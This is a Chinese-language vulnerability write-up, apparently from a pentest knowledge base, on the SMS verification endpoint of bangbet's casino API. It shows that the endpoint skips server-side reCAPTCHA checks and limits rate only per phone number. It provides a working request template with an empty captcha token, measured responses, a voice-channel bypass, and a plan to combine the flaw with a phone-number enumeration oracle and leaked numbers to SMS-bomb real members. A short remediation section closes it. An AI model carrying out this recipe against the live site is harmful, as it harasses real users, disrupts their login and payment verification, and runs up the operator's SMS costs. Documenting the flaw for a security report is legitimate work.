# bangbet casino-api 短信验证码下发接口：服务端不校验 reCAPTCHA + 无按 IP 频控

## 资产 / 指纹
- 入口：`https://casino-api.bangbet.com/api/payments/sms/code`（另有 `/api/payments/sms/voice/call` 语音版）
- 响应信封：`{"result":<int>,"info":<str|null>,"data":<str|null>,"arrs":null,"success":true}`（Spring 风格）
- 前端人机校验：reCAPTCHA Enterprise（site key 硬编码在前端：`6Lc079YqAAAAAMBHgE_fPIEjtdJGQsincmRJsDpT`），提交字段名 `h5Response`
- 同站兄弟面：`/api/center/checkUsername` 等 3 处未授权手机号存在性枚举（1006 已注册 / 1005 未注册）——见知识库 `bangbet-casino-api-center-checkusername-phone-enum-oracle`

## 请求模板
```http
POST /api/payments/sms/code HTTP/2
Host: casino-api.bangbet.com
Content-Type: application/json

{"account":"<国际格式手机号>","sessionId":"","verityCodeType":1,"version":2,"codeLength":4,"did":"<任意设备串>","sourceDomain":"https://www.bangbet.com","h5Response":"","channel":"","platform":3}
```
- `h5Response` 留空串是核心：服务端不校验就仍然下真短信。
- `account` 必须国际格式（肯尼亚 254、加纳 256 等实测可用）。
- `did` 取任意 UUID 样式字符串即可，服务端不做设备级配额。

## 实测响应
```
# ① 空 h5Response 仍下发
HTTP 200 63B
{"result":1,"info":null,"data":"58","arrs":null,"success":true}      # data=该号剩余冷却秒数

# ② 同号 1s 内重发 ×3 → 只有按号冷却
HTTP 200 126B ×3
{"result":1008,"info":"Please wait for a moment to send the verification code again."}

# ③ 同一出口 1s 内换号 → 全部成功（无按 IP / 设备频率上限）
{"result":1,"info":null,"data":"76"}   # 254711122233
{"result":1,"info":null,"data":"98"}   # 256700000123

# ④ 语音接口共用同一计数器，可作旁路
POST /api/payments/sms/voice/call {"account":"254711122233",...}
→ {"result":1008,"info":"Please wait for a moment to send the verification code again."}
```

## 判据
| 现象 | 结论 |
|---|---|
| `result=1` + `data` 有数字 | 短信真实下发成功，`data` 为该号剩余冷却秒 |
| `result=1008` + "Please wait for a moment…" | 该手机号冷却中（58~100s），**不涉及 IP** |
| `result=1` 且 body 体积 ≈63B | 无 captcha 错误体（错误体通常带 captcha/invalid 文案且体积不同） |
| `h5Response` 非空但伪造 | 同样 result=1 → 进一步说明服务端根本没验 |

## 前置条件
1. 匿名可达 `casino-api.bangbet.com`（HTTPS 443，Cloudflare 前置时公网直达即可；执行机有系统代理必须 `--noproxy '*'`）。
2. 无需登录、无需 Cookie、无需 reCAPTCHA token、无需同一 `sessionId`。
3. 号码为国际格式；目标市场为 KE/GH 等。

## 影响面与组合拳
- 单 IP 持号码清单 → 对任意真实会员批量触发短信：短信轰炸、刷短信通道费用、干扰其登录/支付二次校验。
- 与同站 `/api/center/checkUsername`（1006/1005 存在性 oracle，kb id=1556）+ bet-api 完整手机号泄露组合 → 先筛真实会员再精准打击。
- 语音接口 `/api/payments/sms/voice/call` 与短信共用计数器：短信侧被目标风控时可换通道（同样不校验 captcha）。

## 失败/误判排查
- 号码格式非 254/256 → 参数校验失败，别当成"接口修好了"。
- 出现 1008 → 是号码冷却，不是全局限速；换号再测才能判断是否有 IP 级配额。
- 响应体积突变/403 → 大概率是代理或 Cloudflare 边缘页，加 `--noproxy '*'` 重试。
- 判"已修复"的唯一依据：`h5Response` 为空时返回 captcha 相关错误码（非 result=1）。

## 修复建议（供报告用）
服务端必须校验 reCAPTCHA Enterprise token（用 `createAssessment`）、按账号+IP+设备三维配额、加图形/滑块挑战，语音通道同策略。